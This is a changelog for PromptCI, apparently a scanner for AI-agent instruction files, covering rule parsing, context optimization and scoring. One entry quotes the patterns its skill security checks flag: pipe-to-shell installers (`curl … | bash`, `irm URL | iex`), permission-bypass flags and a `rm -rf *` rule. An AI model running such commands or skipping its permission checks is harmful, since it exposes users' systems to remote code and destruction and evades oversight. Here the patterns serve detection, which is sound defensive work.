# Changelog

Notable changes that a release's auto-generated notes (built from pull request titles, see
[.github/release.yml](.github/release.yml)) would not make clear. Copy the **Unreleased** entries
into the GitHub release notes when you publish, then move them under that version's heading.

## Versioning of `@promptci/core`

[Docs/core-api.md](Docs/core-api.md) lists the supported exports of `@promptci/core`. Before 1.0:

- Removing a supported export, or changing it incompatibly, bumps the minor version. The entry for
  that release names the symbol and says what to use instead.
- Internal exports carry no guarantee, but their removals are noted here too.

## Unreleased

- **A name with what it is, written with a dash, is read as a description.** In a list of folders
  and files, "`reporters/` — output reporters", "`scripts/` - release scripts" and "`Makefile` --
  build automation" were read as rules: "output", "release" and "build" are also verbs, so the words
  behind the dash looked like an imperative. They are now read as what they are, in every check
  that reads rules and in `promptci diff`. Found by an exploratory benchmark.
  - `context optimize` kept such a list in the always-loaded file as if each line were a rule. It
    now moves with the rest of its section.
  - This is read only where the words behind the dash open with one of fifteen words that name a
    kind of thing (`access`, `build`, `compile`, `design`, `file`, `log`, `model`, `number`,
    `output`, `query`, `release`, `state`, `tag`, `test`, `type`) and a plain noun follows.
  - Everything else behind a name and a dash stays a rule, as it was:
    - a clause that opens with any other verb ("`make unit` - run unit tests", "`pnpm` — use this
      instead of npm"), even where it describes what a command does;
    - one of the fifteen words used as a verb ("`parser.ts` — test the parser", "`docs/` — build
      and publish the docs");
    - a clause with a negation, "must", "always", "only", "every", "instead of", "prefer", "you" or
      a condition anywhere in it ("`fixtures/` — test data, never load it in production");
    - a rule in a clause further on ("`tests/` — test fixtures; keep one file for each depot"), an
      item of a task list ("- [ ] ..."), and more than one name in front of the dash.
  - One shape changes that can be a rule: one of the fifteen words with a bare noun behind it
    ("`parser.ts` — test edge cases") is now read as a description. "Always test edge cases" or
    "test all edge cases" states the rule.
  - The colon form ("`ac/`: manage the firewall rules") is unchanged.

## 0.6.1

`context optimize` now works to Codex's size limit. When the `AGENTS.md` files a Codex session
reads are still over `project_doc_max_bytes` (32 KiB by default) after the usual moves, more
descriptive text moves until they fit, and when they cannot fit the command names the rules Codex
likely does not read. No rule moves for the limit. A conditional rule behind a label of more than
one name is read as a rule, so `--keep sentences` no longer refuses a change that keeps it. The
checks that read rules, and `promptci diff`, see such rules too, so their findings can change. No
supported export of `@promptci/core` and no field of `report.json` was removed.

- **A rule that opens with a condition or a scope is read behind a label of more than one name.**
  "`out/` vs `reports/`: When adding a report, put it under `reports/`." was read as a
  description: a label was one plain name or one code span, and a rule behind anything else had to
  open its clause. The same went for a rule behind a clause that describes ("The two folders look
  alike; if you add a report, commit it."). Both are now read as rules, by every check that reads
  rules and by `promptci diff`. Found by an exploratory benchmark.
  - `context optimize --keep sentences` writes the bold label of a paragraph in front of the rule
    it keeps. Behind such a label the rule was not read, so `--write` refused with "This change
    would lose 1 directive" for a rule that was still there, word for word.
  - A sentence is read this way only when none of its later clauses opens with a rule, so a
    sentence that was read as a rule keeps its reading. Such a later clause is read more strictly
    than one that opens the sentence; [Docs/sentence-roles.md](Docs/sentence-roles.md) says how.
  - A full-width colon ("：") followed by a space is read like a colon, after a condition and
    before a later clause.

- **`context optimize` brings `AGENTS.md` under Codex's size limit when it can, and names the rules
  Codex does not read when it cannot.** Codex stops reading its `AGENTS.md` files at
  `project_doc_max_bytes`, 32 KiB by default. Since the rules of a section stay in place when it
  moves (#622), a file of many small sections, or one that is mostly rules, could still be over
  that limit after `context optimize`, and the rules past it were not in Codex's context.
  - When the `AGENTS.md` files of a Codex session are still over the limit, more text moves: out
    of the sections that are under 2,000 characters or had too little to move, the section whose
    move saves the most bytes first, until the files fit. The split and the pointer are the ones
    every other section gets, and `--keep blocks|sentences` applies.
  - No directive moves for the limit. A section whose table has a row that reads as a rule is left
    alone by this step, and so is text shorter than the pointer that would replace it.
  - When the files cannot fit (their rules alone are over the limit), only sections that start in
    the part Codex reads move, and the preview and `--write` name each directive Codex does not
    read whole as `file:line`, with its line after the changes. A directive the limit cuts through
    is named first and marked "cut off", with how many of its bytes Codex reads. This is a
    warning: `--write` still writes, and the exit code is 0.
  - For a session in a subfolder the limit is on the root file and the subfolder's file together.
    Sections of the subfolder's file move first; the root file changes only when that file has
    nothing left to move.
  - **The root file can change for a subfolder's session though it fits on its own.** Each such
    move brings more of that session's rules under the limit. The preview names the session on
    each section that moves for it.
  - **Nothing moves where every Codex session fits**, and the files of an agent without this
    limit are not looked at. Where no Codex session's `AGENTS.md` files add up to more than
    32,768 bytes, no section moves for the limit.
  - A subfolder's `AGENTS.md` that is a link to the root file makes Codex read that file twice.
    Its bytes, and what a move saves in it, count twice.
  - The preview marks each such section "for Codex's byte limit" and has a new block that gives
    the size before and after.
  - `@promptci/core`: `OptimizeResult` has a new field `codexLimits`.
    `OptimizedSection.trigger` can be `limit`, and such a section has `limitCwd`, the session it
    moved for. New supported type exports: `CodexLimitOutcome` and `DirectivePastLimit`. Code that
    builds an `OptimizeResult` itself, or that switches over every `trigger`, needs the new field
    and the new value.
  - **Fixed: `context optimize` no longer rewrites a file's line endings.** A file with both CRLF
    and LF lines was written back with CRLF on every line, and was reported as a change when
    nothing else in it changed. Each line now keeps its own ending. The lines the command writes
    take the ending most lines of the file have.
  - See [Docs/cli-reference.md](Docs/cli-reference.md#codexs-byte-limit).

## 0.6.0

PromptCI now reads the rules in your instruction files and tells you what an edit did to them.
`promptci diff` reports the rules an edit lost, moved or weakened (#623), `promptci scan --base`
counts a lost rule against the health score (#624), and `context optimize` keeps rules where the
agent sees them (#622). Token figures for Claude Code and Codex are now fitted to measured usage
(#625): Claude Code's rise by about 58% and Codex's fall by about 4%.

**Before you upgrade:** an inline `promptci-ignore` with no `until=` date no longer hides a security
finding (#649), so a score can drop and a `--fail-on` gate can fail until the ignore gets a date.
Otherwise scoring does not change without `--base`. Two lines of the scan summary and the Markdown
report are reworded, so a script that reads them needs the new wording. No supported export of
`@promptci/core` and no field of `report.json` was removed.

- **The opt-in `dead-ref` check now repairs every `file://` link of an instruction file in one fix.**
  An agent or editor writes `[x](file:///Users/ana/shop/src/x.ts)`, which opens on one computer.
  The recipe went by the file name alone, so it skipped directories, names that more than one
  directory has and some file types, and fixed a file's links one finding at a time. It now works
  out the checkout folder from the links themselves. On 186 public repositories with such links,
  every rewritten link names a file or directory that exists.
  - One finding per instruction file, "Broken file:// links", replaces one per link for the links
    it can repair, so their `dead-ref-*` ids change. Links it cannot repair keep theirs.
  - A `file://` link is no longer re-pointed at a file only because it has the same name: the
    address can be into another repository. See [Docs/cli-reference.md](Docs/cli-reference.md).
- **`context optimize` no longer refuses a change over a table that Markdown does not render.** A
  table whose delimiter row has more or fewer cells than its header, or rows with no delimiter
  row, were read as one wrapped paragraph. A sentence then ran on from the end of one row into the
  next and could be read as a rule. `context optimize` moves each row by itself, so the rewritten
  file held the row word for word and no such rule, and `--write` refused with "This change would
  lose 1 directive" for a rule that was never there. Found by an exploratory benchmark.
  - Outside a table that Markdown renders, a line that starts with a pipe is now read by itself,
    as the text between its pipes. It reads the same way whatever lines are around it, and a rule
    on it is still a rule: `promptci diff` and `promptci scan --base` report it lost when the line
    is deleted. In a table that Markdown renders, a cell is a label as before.
  - A wrapped line of a paragraph or list item that starts with a pipe ("- Never pipe output
    into", then "| tee, since it hides exit codes.") stays with its block. `context optimize` used
    to cut the block there and could move the second half of a rule.
- **Breaking: an inline `promptci-ignore` with no end date no longer hides a security finding.** As
  announced in 0.5.4. The finding is reported, scored and gated on, so a repository with such an
  ignore can see its score drop and its `--fail-on` gate fail after upgrading. Each scan names the
  annotation: `promptci-ignore at AGENTS.md:21 has no end date, so 1 security finding it covers is
  reported`.
  - To keep hiding it, add `until=YYYY-MM-DD`, at most 90 days ahead:
    `<!-- promptci-ignore: security until=2027-03-31 reason: Rotating the key. -->`.
  - It goes by the check, not the category the annotation names, so `all` and `finding/<id>` need
    the date too. Ignores on other findings are unchanged.
  - `report.json`: `ignores.undatedSecurity` now lists the annotations whose security findings are
    reported for want of a date. Its shape is unchanged.
  - `@promptci/core`: `scan()` and `applySuppressions` hide a security finding only when given a
    scan date (`asOf`) to judge `until` against. The MCP server passes none, so there no inline
    ignore hides one.

- **"No setup or validation commands found" reads `python3` and `unittest` commands (#621).** A
  file whose only check was `python3 -m unittest discover -s tests` was reported as having none.
  `python3` and a versioned `python3.12` now count wherever `python` did (`-m venv`, `-m pip`,
  `-m build`, `setup.py`), and so does `-m unittest`.

- **`context optimize` reads the symlinked names of the instruction files.** With `AGENTS.md ->
  CLAUDE.md`, Codex reads `CLAUDE.md` by the link. The scan, `promptci diff` and the token
  estimates already counted it for Codex. `context optimize` picked the files to rewrite from a
  load model built without the link names. The one visible effect: it rewrote an `AGENTS.md` that
  no agent loads, because `AGENTS.override.md` is a link to another file and Codex reads that in
  its place.
  - `@promptci/core`: `optimizeContext` takes the names as `options.aliases`, and
    `scanFilesWithAliases`, which returns them, is now a supported export. `scanFiles` still
    returns each text once and no link names, so a load model built from its result alone gives
    Codex no file under `AGENTS.md -> CLAUDE.md`.
  - "README dominates scanned instruction context" no longer says an `@` import loads the README
    when an instruction file is a link to it (`AGENTS.md -> README.md`). It names the link.
  - A link that points out of the scanned directory is still never read.

- **The health score no longer rewards deleting instructions when it is given a base (#624).** A
  shorter file has fewer findings, so an edit that removed a repository's rules could score higher
  than the original. In our benchmark runs, instruction files that an agent rewrote from the
  PromptCI report reached the top score while missing rules the repository relied on.
  - New flags: `promptci scan --base <ref>` and `promptci scan --base-dir <dir>`. The scan makes
    the comparison `promptci diff` makes, and every rule or command it reports as lost is a
    finding, `lost-directive-<hash>` ("Possible lost rule: ..."), that names the rule and where
    the base had it.
  - A lost rule is a `warning` and costs 3 health-score points. A lost command, a rule that names
    a command in a code span, or a prohibition costs 6. All lost rules together cost at most 40.
    It is never `high`, so `--fail-on high` passes and a rule can still be removed on purpose.
  - A rule removed on purpose is accepted the way any finding is suppressed, with a reason:
    `<!-- promptci-ignore: finding/<id> reason: ... -->` in the file the rule was in, or, when the
    scan does not read that file, in an instruction file at the scan root. `checks` can turn the check off, defer it
    or change its severity.
  - Weakened, moved and reworded rules are not findings and cost nothing. The scan summary and the
    report count them; `promptci diff` lists them.
  - **Without a base nothing changes**: no comparison, no new finding, the same score.
  - The Markdown report now says under the score what it measures: the hygiene of the instruction
    files, not how well agents follow them. So do the README and
    [Docs/cli-reference.md](Docs/cli-reference.md#what-the-health-score-measures).
  - `report.json` has a `directiveComparison` block when a base was given (the base, how many
    rules are lost, weakened, moved, reworded and unchanged, and how many of the lost ones are
    scored findings).
  - An instruction file that is there and cannot be read (permission denied) now makes a
    directive comparison incomplete, in `promptci scan --base` and in `promptci diff`, where it
    was read as a file with no rules. `promptci diff --fail-on` fails on an incomplete comparison.
  - New in `@promptci/core`: `ScanInput.directiveComparison`, the types `DirectiveComparisonInput`
    and `ReportDirectiveComparison`, and the tags `LOST_DIRECTIVE_TAG`, `LOST_COMMAND_TAG` and
    `LOST_PROHIBITION_TAG`. `scorePoints` (internal) now reads a finding's tags.
- **Fixed: a list item that wraps onto a line starting with a number is read whole.** In a list
  item such as `- Never run the Makefile that was retired in` / `2019. It was slow back then.`,
  the second line was read as a new list item, so the rule ended at "retired in". `promptci diff`
  then reported the rule as reworded when an edit only moved the line break, and the findings that
  read sentences saw two half sentences. Under a commands heading, such a line with a command in
  backticks was also listed as a command. A line that starts with a number is now a list item
  only where Markdown reads it as one. In a paragraph, or indented under the text of its list
  item, only a list that starts at 1 interrupts the text, so the year is text. Left of the item's
  text the line is outside the item, and any number starts a list there: `2.` under a wrapped
  step 1, or `3.` directly under a bullet list. After a blank line, under a heading or at the
  start of the file, a list may still start at any number. The sentence layer and
  `context optimize` now share this rule. For `context optimize` that changes two readings from
  #622: a year that is not indented under its bullet starts a list, as Markdown renders it, and
  `2.` indented by one space under step 1 is a step, not text. Three more readings follow
  Markdown. Columns are counted with tab stops, so the text of `-<tab>item` starts in column 4
  and a wrapped line behind one tab stands in it. A bullet or number that is indented four
  columns or more past the block it stands in is text of the line above, not a list item. And a
  list item whose marker is followed by five blanks or more opens with indented code, not with a
  paragraph, so a list that starts at any number may follow it directly.
- **Fixed: the directive self-check leaves out a changed file on another Windows drive.** The check
  that `promptci fix` and `promptci context optimize --write` run on their own output compares only
  files inside the scanned directory. A changed file above that directory was already left out. On
  Windows, one on another drive or on a network share was not, because its path relative to the
  directory is its whole path. Neither command passes such a file, so this matters only to a caller
  of `checkDirectivesKept` or `diffDirectivesForChanges` in `@promptci/core` that does.
- **Token figures for Claude Code and Codex are now fitted to measured token usage (#625).** A
  report's per-agent token figures are characters ÷ 4 times a per-agent factor, and the factor
  table is now version `2026-12-25`:
  - **Claude Code: ×1.575** (95% interval 1.533 to 1.646). Its figures rise by about 58%.
  - **Codex: ×0.959** (95% interval 0.943 to 0.99). Its figures fall by about 4%.
  - Every other agent keeps the factor 1, so its figures do not change.
  - What changes: the headline "Instruction tokens per request", each agent's context total, the
    effective-context view, "In flagged sections", and the estimated cost priced from them. With a
    Claude Code context and another agent's in one repository, the headline can now name Claude
    Code where it named the other agent.
  - What does not change: findings, the health score, baselines and fingerprints. The size checks
    compare characters, and a file's or a finding's own `estimatedTokens` stays characters ÷ 4.
  - The factors were fitted on 60 public repositories with a root AGENTS.md, 2026-12-25, Claude
    Code 2.1.337 / Codex 0.174.0. [Docs/token-estimates.md](Docs/token-estimates.md#the-current-factors)
    describes the measurements and how far a single repository can be from the factor.
  - `report.json` states the version in `metrics.tokenEstimator.factorVersion` and in
    `effectiveContext.tokenFactorVersion`, so two reports with different figures for the same files
    can be told apart.
- **Token figures are named for what they count, and say how they were estimated (#625).**
  - The scan summary's "Tokens loaded per agent turn" line is now "Instruction tokens per request",
    and the Markdown report's "Estimated instruction tokens" header is "Estimated instruction
    tokens per request". A script that reads either line needs the new wording; `report.json` keeps
    its field names.
  - Reports state the estimator: `metrics.tokenEstimator` in `report.json` (`name`,
    `factorVersion`, `factors`, `accuracy`), `tokenEstimator` and `tokenFactorVersion` under
    `effectiveContext`, a **Token estimate** line in the Markdown header, and a `Token estimate:`
    line in the scan summary and in `context analyze`.
  - PromptCI scales the characters ÷ 4 estimate by a fixed factor per agent, from a versioned
    table (see the entry above for the current factors).
    `scripts/fit-token-factors.mjs` fits the factors from measured token usage;
    [Docs/token-estimates.md](Docs/token-estimates.md) says which figures a factor scales.
  - The total-size finding ("Total instruction context may be too large" and "is very large") now
    says that its token figure is characters ÷ 4 with no per-agent factor, and that it is about the
    largest per-agent context by characters. The size checks compare characters, so a new factor
    version changes no finding. The finding's id, fingerprint and thresholds are unchanged.
  - New supported exports of `@promptci/core`: `TokenEstimatorInfo`, `AgentTokenFactorInfo`,
    `TOKEN_ESTIMATOR`, `TOKEN_FACTOR_VERSION` and `describeTokenEstimator`. Also exported, as
    internal names that may change in any release
    ([Docs/core-api.md](Docs/core-api.md#internal-exports)): `AGENT_TOKEN_FACTORS`,
    `agentTokenFactor`, `calibrateTokens` and `FittedTokenFactor`.
- **New command: `promptci diff --base <ref>` tells you which rules an edit lost, moved or
  weakened (#623).** In our benchmark runs, agents that rewrote instruction files from a PromptCI
  report often deleted rules, or moved them out of the files their agent loads, and the rewritten
  files still scored well.
  - It lists the directives of both sides (rule sentences, and the commands under headings such as
    Commands and Testing) and how each agent reaches each one: always, on demand (and through which
    line), or not at all.
  - Every directive of the base side is `unchanged`, `reworded` (as reachable, but in words
    different enough to read again), `moved` (always loaded before, on demand now), `weakened`
    ("must" became "should", "never" became "avoid") or `lost` (an agent that could reach it no
    longer can).
  - `--fail-on lost|weakened|moved|reworded` exits 1, to gate CI or an agent's edit loop. `--json`
    lists every directive with its place before and after. `--base-dir <dir>` compares two
    directories without git.
  - Both sides are read with the base side's `.promptci/config.json`, so a change cannot switch
    the check off by excluding a file. The report names the files the head's configuration would
    leave out.
  - Matching tolerates rewording and is a heuristic. Every match states its reason. See
    [Docs/cli-reference.md](Docs/cli-reference.md#diff-which-rules-an-edit-lost-moved-or-weakened).
- **`promptci fix` and `promptci context optimize --write` refuse an edit that loses a directive
  (#623).** Both compare the repository before and after their own changes. `fix` skips the fix and
  exits 1; `context optimize --write` writes nothing; both name the directives. They also refuse
  when the comparison could not be completed. `context optimize --write` warns, and still writes,
  when a rule only moves out of the always-loaded file. One case the refusal catches today:
  `context optimize` moves a section of a subdirectory's instruction file that names a
  neighbouring document in plain words, by a relative path, so the path no longer leads there and
  that document's rules can no longer be reached.
- **Fewer wrong directives.** A status record ("Active Task: fix the login bug", or a paragraph of
  "Label: value" lines) and a report of nothing ("No findings.", "No tests yet.") are no longer read
  as rules, so `context optimize` no longer keeps them in place. "No tests should be skipped" is
  now read as a prohibition.
- `@promptci/core`: new supported exports for the above, listed under "Directives" in
  [Docs/core-api.md](Docs/core-api.md#directives): `extractDirectives`, `classifyLine`,
  `buildDirectiveInventory`, `readDirectiveInventory`, `diffDirectiveInventories`,
  `diffDirectivesForChanges`, `checkDirectivesKept` and their types.
- **`review-diff --path` through a symbolic link compared the wrong base.** git names the real
  directory, so a scan path that kept a link (`/home/me/app` where `/home` links to `/var/home`)
  was not below the repository root by name, and the base side was read from outside the temporary
  worktree. A regression could then pass as "no new issues". Both paths are now compared in their
  real form.

- **`context optimize` keeps your rules where the agent sees them (#622).** It used to move a whole
  section into a new file and leave "For details, see <file>". In our benchmark runs, agents then
  followed the rules of a moved section less often: nothing told them the file held a required step,
  so they did not open it.
  - The directives of a moved section now stay in place: sentences that say what to do or not do,
    and the commands under headings such as Commands and Testing. The text around them moves.
  - The pointer says what the new file holds and when to read it, for example: `Background and
    examples for "Commands" (Flags): [Docs/commands.md](Docs/commands.md). Read it when a command
    above fails or you need an option that is not shown here.`
  - A large section is left alone when fewer than 500 characters would move once its directives
    stay. Files that are mostly rules therefore shrink less than before, or not at all.
  - A rule stays even when it holds a volatile line (a branch name, a date). A paragraph, list
    item or code fence with a volatile line moves whole only when no directive starts in it, and a
    volatile list item stays when a rule is nested under it.
  - When a table row that reads as a rule moves with its table, the pointer and the preview say so.
  - New option `--keep sentences`: keep only the sentences that are directives and move the other
    sentences of their paragraph or list item. A sentence is never cut, and a paragraph stays
    whole when a cut would split emphasis, a code span, a link or a quotation. A bold label that
    opens the paragraph or item (`**Money:**`) is written on both sides. A sentence that limits
    or extends the rule before it stays with that rule ("Unless the branch is yours.", "This also
    applies to tax rates."): it is known by its first word or by "the only exception", so some
    background that opens with "It" or "This" stays too. The default, `--keep blocks`, keeps the
    whole paragraph. The size limit applies in both modes, so choose the mode for the first run.
  - A wrapped line that starts with a number ("2019. It was slow back then.") is text of its
    paragraph, as Markdown reads it, and not a list item: the paragraph is no longer cut there.
  - When a later run moves more of a section that already has this command's pointer, the text
    is added to the document that pointer names. The section keeps one pointer and one document.
  - **Fixed: relative links in moved text.** A relative link or image was copied as written, so
    in `Docs/` it named a different file, for root and subfolder instruction files alike. Links,
    images, reference definitions and the `href` and `src` of an HTML tag are now rewritten for
    the new folder, and a link to a heading of the instruction file points back at it. A link
    whose text is wrapped over lines is rewritten too. Code spans, code fences, indented code
    blocks and placeholders such as `<name>.md` are left as written.
  - The preview lists each line of a split section as `stay`, `move` or `both`, and each rewritten
    file's size before and after.
  - Fixed: a line that starts like a date line or like pasted scan output ("date", "Files
    scanned:") and goes on with a very long run of white space took time that grew with the square
    of its length. Both patterns now read such a line once.
  - `@promptci/core`: `OptimizeResult` gains `sections` and `sizes`, `OptimizeOptions` gains
    `minMovedCharacters` and `keep`, and `OptimizedSection`, `OptimizedLine`, `OptimizedFileSize`
    and `KeepUnit` are new supported types. `changes` now lists new files in the order of their
    sections.
- **Fixed: more lines built against a pattern are read in one pass.** A scan runs on any
  repository, so an instruction file or a workflow can hold a line made to slow a pattern down.
  Forty-one places in `@promptci/core` used a pattern that took time growing with the square of
  such a line: about 5 seconds for a 120 KB line, where one pass takes a few milliseconds. They
  read YAML and frontmatter keys, `#` comments, `cd` commands, code spans, tree drawings,
  "run pnpm test" in prose, the `reason:` of a `promptci-ignore`, and the ends of paths. Each is
  now a reader in `packages/core/src/linear-readers.ts` that walks the line once. No finding
  changes: every reader gives what its pattern gave, checked on 10.5 million generated lines.

## 0.5.9

Fewer wrong findings from the skill security checks and the version, package-manager and test-tool
checks, and nine new unscored hints for Claude Code settings and rule files that may have no effect.
Health scores can rise where one of the wrong findings fired. No finding id changed, and no
supported export of `@promptci/core` was removed.

- **Skill security checks no longer report what a skill only talks about.** On the precision train
  sets this removes 13 wrong scored findings and no right one.
  - `skill-supply-chain-permission-bypass`: the mode name `bypassPermissions` in prose or a code
    comment counts when it is set as a value (`--permission-mode bypassPermissions`) or the sentence
    tells the reader to use it, not in "ignored under auto, bypassPermissions or acceptEdits". Flags
    such as `--dangerously-skip-permissions` are always reported.
  - `skill-supply-chain-remote-exec`: a pipe to a shell in prose with no address near it ("when run
    via `irm URL | iex`, ...", ``curl -sL …/install.sh | bash``) counts only when the sentence tells
    the reader to run it. Any match with an address, and any in a code block, is still reported.
  - `skill-supply-chain-unpinned-remote-dep`: a made-up package (`your-registry-cli@latest`) is
    skipped. A dependency that stands only in examples (an argument the reader fills in, or a block
    introduced by "for example" or "e.g.") is still reported, as an unscored hint.

- **"Since Laravel 11, ..." is a fact about a release, not the version in use.** The version conflict
  and version mismatch checks skip it; "Since Node 18 is our runtime, ..." still counts.

- **The command list RTK writes into CLAUDE.md is not read as this repository's commands.** `rtk npm
  run <script>` no longer makes a pnpm repository look like an npm one, nor `rtk vitest` a Jest one.
  `rtk npm run build` written elsewhere in the file still counts.

- **A test tool installed in any workspace package is in use.** `manifest-js-tooling-mismatch` read
  only the root `package.json`, so a monorepo with Jest at the root and Vitest in its packages was
  told that Vitest is not used.

- **New unscored hints for Claude Code settings and rule files that may have no effect.** Claude Code
  skips an entry it cannot read without stopping, so these are easy to miss. A repository with an
  existing baseline can see new findings under `--fail-on-new warning`.
  - Permission rules: `ai-config-permission-malformed` (`Bash(npm run lint) --fix`, an unclosed `(`,
    parentheses on an `mcp__` rule, an allow rule such as `mcp__*`) and
    `ai-config-permission-unknown-tool` (`Shell(rm -rf *)`; the tool is `Bash`).
  - Hooks: `ai-config-hook-unknown-event`, `ai-config-hook-unknown-type` and
    `ai-config-hook-unknown-matcher`.
  - `.claude/rules` files: `ai-config-claude-rule-dead-glob` (no file matches any `paths` pattern),
    `ai-config-claude-rule-invalid-glob` (an unclosed `[`), `ai-config-claude-rule-unknown-field`
    (scoped with `globs` or `path` instead of `paths`) and `ai-config-claude-rule-fm-error` (an
    unclosed quote).

  The seeded recall benchmark goes from 34 to 45 of 64 caught, and the CLI shows 31 instead of 20.
  None of the nine fires on the precision train sets, so how often they are right on real
  repositories is not measured yet.

- **The Claude Code tool list matches the tools reference of 2026-12-22**: 14 tools added. The removed
  `SendFeedback` and `TaskOutput` are still accepted.

## 0.5.8

Five scanner-accuracy changes (#606, #607, #608, #609, #610): two new checks, seven checks that no
longer cost points, and a benchmark for what the scanner misses. Health scores can rise where one of
the seven fired. No supported export of `@promptci/core` was removed.

- **New check `missing-import` (#609).** On by default, warning, unscored hint. It reports an
  `@path` import in CLAUDE.md or GEMINI.md, or in a file one imports (to the documented depth),
  whose target does not exist; a target that exists only with other letter case is named. Package
  names, handles, e-mail addresses, home and absolute paths, gitignored and `*.local.md` files,
  paths inside a package, text in code, and source or config paths inside a sentence are not read as
  imports. With the opt-in `dead-ref` check on, an import it reports keeps its `dead-ref` finding, so
  one missing import is one finding. A repository with an existing baseline can see new findings
  under `--fail-on-new warning`.

- **New checks `config-mismatch-*` (#610).** Unscored cross-reference hints for an instruction that
  states a setting the repository's own config sets differently: `indent` (Prettier, EditorConfig),
  `quotes` and `semicolons` (Prettier), `dev-port` (the `--port` of a `vite` or `next dev` script),
  `coverage` (Jest, Vitest, coverage.py) and `import-alias` (an alias no tsconfig, bundler config or
  `imports` map defines). A sentence counts only when it plainly states the setting, and a style rule
  only where the files it covers are JavaScript or TypeScript. The CLI lists them, and
  `--fail-on-new` counts them, only with `--cross-reference-hints`.

- **Six checks that never had a right finding are now unscored hints (#607):** `within-section-dup`,
  `destructive-command`, `security-pack-unignored-dirs`, `security-pack-inspect-reports-first`,
  `nextjs-missing-app-router-guidance` and `skill-supply-chain-remote-eval`. Ids, severities and
  fixes are unchanged, and `--fail-on` still fails on a high `remote-eval` finding. Four of them also
  misread less: code inside a fence, and paragraphs labelled Incorrect/Correct or Option A/B, are not
  repeated prose; a passive or perfect "read", or "read access", is not an instruction to read reports
  first; a `build/` that holds only packaging resources is not generated output; and "RSC",
  `"use client"` and skill guidance count as App Router guidance.

- **`missing-context` no longer reads "Do not hardcode API keys" as a credential section (#608).** A
  credential counts only when a sentence documents one: how it is obtained, where it is stored, or
  which one a task needs. Prohibitions, examples, headings, table cells and code are ignored. The
  finding names the file and line, is now an unscored hint, and keeps its id, so existing ignores
  still apply.

- **`pnpm bench:recall` measures what the scanner misses (#606).** 64 repositories with one seeded
  defect each, over 14 areas. 0.5.7 caught 26 (41%) and the CLI showed 17 (27%); this version catches
  34 (53%) and shows 20 (31%). `--update` refreshes the expectations and refuses a regression without
  `--accept-regressions`. The cases are written by hand, so the rate says which kinds of defect have a
  check, not how often the scanner is right or wrong on real repositories.

## 0.5.7

Fixes from the fresh6 holdout and the train-set re-runs (#598, #601, #602, #603, #604). The
`auto-gen-header` check is removed, generated per-tool copies of rules and skills are no longer
reported as duplicates, and two noisy hints are opt-in. Health scores can rise where
`auto-gen-header` fired. No supported export of `@promptci/core` was removed.

- **The `auto-gen-header` check is removed.** It called a file with an "AUTO-GENERATED — DO NOT
  EDIT" stamp hand-maintained when it was longer than five lines and the stamp cited no source the
  repository holds. Stamps are almost always true: every labelled finding was wrong (0 of 15 on the
  precision train sets, 0 of 28 on the fresh6 holdout), and on 83 public repositories with such
  stamps it was right about once in 335. It was scored, so health scores rise where it fired. A
  `checks` entry that still names `auto-gen-header` is accepted and ignored. The `do-not-edit`
  hint (a stamp with no generator note) is unchanged.

- **Per-tool rule copies a generator renders are no longer duplicates (`duplicate`).** A
  repository that ships its own rule generator (an `init` that writes `templates/rules/x.md` into
  `.claude/rules/x.md` and `.cursor/rules/x.mdc`) commits the rendered copies too, and each was
  reported as a duplicate of the others, often at `high`. Copies that no agent loads together are
  now left alone when a file with the same stem under a `template/` or `templates/` directory of the
  repository holds at least 80% of each copy's sections (front matter aside). A hand-kept mirror
  with no template, and copies one agent loads together, are still reported. On the precision
  train sets this removes 16 of 20 wrong content-duplicate findings and no right one. A hosted scan
  that has file names but not file contents cannot read the template, so it reports as before.

- **Two noisy hints are off by default.** `per-file-behavior` ("No behavioral guidance in
  CLAUDE.md") was right 2 of 25 times on the precision train sets and 0 of 77 on the holdouts, and
  the heading-prefix hint ("Overlapping section headings in one file") 3 of 19 times. Both are now
  opt-in, like `dead-ref`: give one a severity in `checks` to run it. The heading-prefix hint has
  its own check id, `duplicate-heading-prefix`, so its finding ids change from `duplicate-<hash>`
  to `duplicate-heading-prefix-<hash>`; a baseline still matches it by fingerprint. Neither was
  scored, so health scores do not change.

- **Quoted "do not edit" stamps and C/C++ build commands are no longer misread (#598).** A "do
  not edit" in a code span or quotation marks (the file quoting the stamp its generated outputs
  carry), or in a later sentence of a list item that says another file is generated, is no longer
  read as the file's own header. CMake (`cmake ..`, `cmake -B`, `cmake --build`), CTest, Meson and
  Bazel commands now count as setup commands, so "No setup or validation commands found" stops
  firing on C and C++ projects that list them.

- **Copies of one skill no longer "share a trigger description" (`ai-config-skill-overlap`).**
  Repositories keep the same skill in each tool's folder (`.claude/skills/`, `.codex/skills/`,
  `.agents/skills/`); when every copy has the same name and text there is nothing to choose
  between, so they are not reported. Descriptions are also compared on letters of every script,
  so two different Chinese descriptions are no longer reduced to the same ASCII fragments. Train
  sets: -69 wrong, 0 right lost; on the holdouts the check drops 95 findings on fresh6 and 7 on
  fresh4, none of them right.

## 0.5.6

Three precision changes that landed after 0.5.5 was cut. Broken-reference checks are off by
default (#436), version conflicts no longer count against the health score (#443), and three skill
supply-chain readings stay quiet where nothing can leave the script (#595). Health scores can rise.
No supported export of `@promptci/core` was removed; `RuleEntry.optIn` and `isOptInEnabled` are new.

- **Broken-reference checks are off by default (#436).** "Broken file reference" (`dead-ref`) and
  "Skill references a bundled file that may not exist" (`ai-config-skill-dead-ref`) are now opt-in,
  like `action-pin`: a scan reports none of their findings, not even under `hiddenHints`, until
  `checks` gives one a severity:

  ```json
  { "checks": { "dead-ref": { "severity": "warning" }, "ai-config-skill-dead-ref": { "severity": "warning" } } }
  ```

  They were the most frequent findings and the least often right. Four rounds of rules (#544, #564,
  #579, #592) raised them to 42% and 17% right on the precision benchmark's train sets, while the
  holdout set stayed at 0 of 47 and 1 of 111: the wrong ones are run-time outputs, files in other
  repositories, placeholders and shorthand that a rule tuned on one repository does not catch in the
  next. Nothing scored changes (both were unscored hints), so health scores do not move. What you
  lose by default: the stale paths they did find, and `promptci fix` re-pointing a broken markdown
  link, which now needs `dead-ref` asked for. `review-diff`'s broken references, where the pull
  request deletes or renames the file, are a separate check and still run.
  - Core API: `RuleEntry.optIn` marks an opt-in check, `isOptInEnabled(id, input)` says whether one
    runs, and `report.checks` counts one as applicable only when it is asked for. `ScanInput` is
    unchanged; a library caller that wants the old output passes the `checks` above.
  - `pnpm bench:precision --opt-in dead-ref,ai-config-skill-dead-ref` still measures them.

- **Version conflicts are unscored hints, at warning at most (#443).** "Version conflict: Python
  (2 vs 3)" was reported at high and counted against the health score when the files load
  together. Graded on the six labelled train sets, no version conflict was ever judged right (0 of
  3 labels), so it now gets the treatment directive conflicts have had since #412: reported, at
  warning at most, and not scored. A repository with such a finding scores higher than before.
